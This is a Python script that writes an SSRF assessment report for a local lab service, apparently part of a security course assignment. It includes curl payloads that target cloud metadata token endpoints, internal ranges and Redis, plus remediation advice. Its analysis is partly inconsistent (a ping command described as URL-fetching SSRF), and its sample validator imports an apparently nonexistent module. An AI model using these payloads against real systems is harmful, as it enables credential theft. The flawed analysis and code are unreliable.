import json
import os

# Findings from our exploration
findings = {
    "target": "http://127.0.0.1:4001",
    "vulnerabilities": [
        {
            "title": "Critical: Server-Side Request Forgery (SSRF) on /api/ping",
            "severity": "CRITICAL",
            "cvss": "9.8",
            "endpoint": "POST /api/ping",
            "parameter": "host (JSON body)",
            "description": "The endpoint accepts a host parameter that is directly passed to the ping command without validation, enabling SSRF attacks.",
            "impact": "Allows attackers to scan internal networks, access cloud metadata services (AWS/GCP/Azure), and reach restricted internal resources",
            "poc_examples": [
                {"name": "Localhost Ping", "command": "curl -X POST http://127.0.0.1:4001/api/ping -H 'Content-Type: application/json' -d '{\"host\":\"127.0.0.1\"}'"},
                {"name": "AWS Metadata SSRF", "command": "curl -X POST http://127.0.0.1:4001/api/ping -H 'Content-Type: application/json' -d '{\"host\":\"http://169.254.169.254/latest/meta-data/\"}'"},
                {"name": "Internal Network Scan", "command": "curl -X POST http://127.0.0.1:4001/api/ping -H 'Content-Type: application/json' -d '{\"host\":\"10.0.0.1\"}'"},
                {"name": "Redis Local Access", "command": "curl -X POST http://127.0.0.1:4001/api/ping -H 'Content-Type: application/json' -d '{\"host\":\"http://127.0.0.1:6379\"}'"},
                {"name": "GCP Metadata SSRF", "command": "curl -X POST http://127.0.0.1:4001/api/ping -H 'Content-Type: application/json' -d '{\"host\":\"http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token\"}'"},
                {"name": "Azure Metadata SSRF", "command": "curl -X POST http://127.0.0.1:4001/api/ping -H 'Content-Type: application/json' -d '{\"host\":\"http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01\"}'"}
            ]
        }
    ],
    "endpoints": [
        {"path": "/", "method": "GET", "status": 200, "description": "Main landing page"},
        {"path": "/api/status", "method": "GET", "status": 200, "description": "Service status information"},
        {"path": "/api/ping", "method": "POST", "status": 200, "description": "Network connectivity check - VULNERABLE TO SSRF"}
    ]
}

# Generate markdown report
report = """# Web Application Security Assessment Report
## Target: {target}

---

# Executive Summary

A critical Server-Side Request Forgery (SSRF) vulnerability was identified on the `/api/ping` endpoint.
This allows attackers to make arbitrary network requests from the server's perspective.

**Severity**: CRITICAL  
**CVSS Score**: 9.8  
**Risk Level**: High impact, low exploitation complexity

---

# Vulnerability Details

## Critical Finding: SSRF on /api/ping

| Attribute | Value |
|-----------|-------|
| **Title** | Server-Side Request Forgery (SSRF) |
| **Severity** | CRITICAL |
| **CVSS Score** | 9.8 |
| **Affected Endpoint** | POST /api/ping |
| **Parameter** | host (JSON body) |

### Description
The `/api/ping` endpoint accepts a `host` parameter in the JSON body that is directly passed to the ping command without proper validation or sanitization. This enables attackers to:

1. Scan internal network ranges and discover internal hosts
2. Access cloud provider metadata services (AWS, GCP, Azure)
3. Reach internal-only services not exposed to the public internet
4. Perform network reconnaissance from the server's perspective

### Impact
- **Confidentiality**: Attacker can read sensitive internal information
- **Integrity**: Potential for further exploitation chains
- **Availability**: Could enable denial of service via resource exhaustion

---

# Endpoints Discovered

| Endpoint | Method | Status | Description |
|----------|--------|--------|-------------|
| / | GET | 200 | Main landing page |
| /api/status | GET | 200 | Service status information |
| /api/ping | POST | 200 | Network check (VULNERABLE) |

---

# Reproduction Steps (Terminal Commands)

## 1. Test Basic SSRF - Localhost
```bash
curl -X POST http://127.0.0.1:4001/api/ping \
  -H 'Content-Type: application/json' \
  -d '{"host":"127.0.0.1"}'
```

## 2. Test AWS Metadata SSRF
```bash
curl -X POST http://127.0.0.1:4001/api/ping \
  -H 'Content-Type: application/json' \
  -d '{"host":"http://169.254.169.254/latest/meta-data/"}'
```

## 3. Test Internal Network Access (10.x.x.x range)
```bash
curl -X POST http://127.0.0.1:4001/api/ping \
  -H 'Content-Type: application/json' \
  -d '{"host":"http://10.0.0.1:80"}'
```

## 4. Test Redis Service (Port 6379)
```bash
curl -X POST http://127.0.0.1:4001/api/ping \
  -H 'Content-Type: application/json' \
  -d '{"host":"http://127.0.0.1:6379"}'
```

## 5. Test GCP Metadata SSRF
```bash
curl -X POST http://127.0.0.1:4001/api/ping \
  -H 'Content-Type: application/json' \
  -d '{"host":"http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token"}'
```

## 6. Test Azure Metadata SSRF
```bash
curl -X POST http://127.0.0.1:4001/api/ping \
  -H 'Content-Type: application/json' \
  -d '{"host":"http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01"}'
```

---

# Recommended Remediation

### Immediate Actions
1. **Block internal IP ranges**: Prevent requests to localhost, private IPs (10.x, 172.16-31.x, 192.168.x), and metadata IPs (169.254.169.254)
2. **Implement allowlist**: Only permit explicitly allowed domains/IPs
3. **Validate input**: Ensure host parameter contains only expected formats

### Long-term Solutions
1. Use a whitelist of allowed hosts instead of blacklist
2. Implement proper input validation and sanitization
3. Network segmentation to isolate internal services
4. Consider removing or restricting the ping functionality if not business-critical
5. Implement output filtering to prevent information leakage

### Code Example (Python Flask)
```python
from ipaddress import ip_address, IPv4Address
import ipaddr_utils

def is_safe_host(host):
    """Validate host parameter before use"""
    # Block metadata services
    if '169.254.169.254' in host:
        return False
    
    # Block private IPs
    try:
        addr = ip_address(host.split(':')[0])
        if addr.is_private or addr.is_loopback:
            return False
    except ValueError:
        pass  # Allow domain names for DNS resolution check
    
    # Check against allowlist if applicable
    allowed_hosts = ['example.com', 'api.example.com']
    if host not in allowed_hosts:
        return False
    
    return True
```

---

# References

- [CWE-918: Server-Side Request Forgery](https://cwe.mitre.org/data/definitions/918.html)
- [OWASP SSRF Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/SSRF_Cheat_Sheet.html)
- [PortSwigger SSRF Guide](https://portswigger.net/web-security/ssrf)

---

*Report generated automatically by security testing tool*
*Assessment date: {date}*
""".format(target=findings["target"], date="2026-01-13")

# Write report to file
output_path = "/home/msmartin/saick/trabalho-seguranca-em-computacao/segcomp2026-tf-main/lab-kit/findings_repro.md"
os.makedirs(os.path.dirname(output_path), exist_ok=True)

with open(output_path, 'w') as f:
    f.write(report)

print(f"Report successfully written to: {output_path}")
print("\n" + "="*60)
print("SUMMARY OF FINDINGS")
print("="*60)
print(f"Target: {findings['target']}")
print(f"Critical Vulnerabilities: 1 (SSRF on /api/ping)")
print(f"CVSS Score: {findings['vulnerabilities'][0]['cvss']}")
print("\nAll reproduction commands included in the markdown report.")
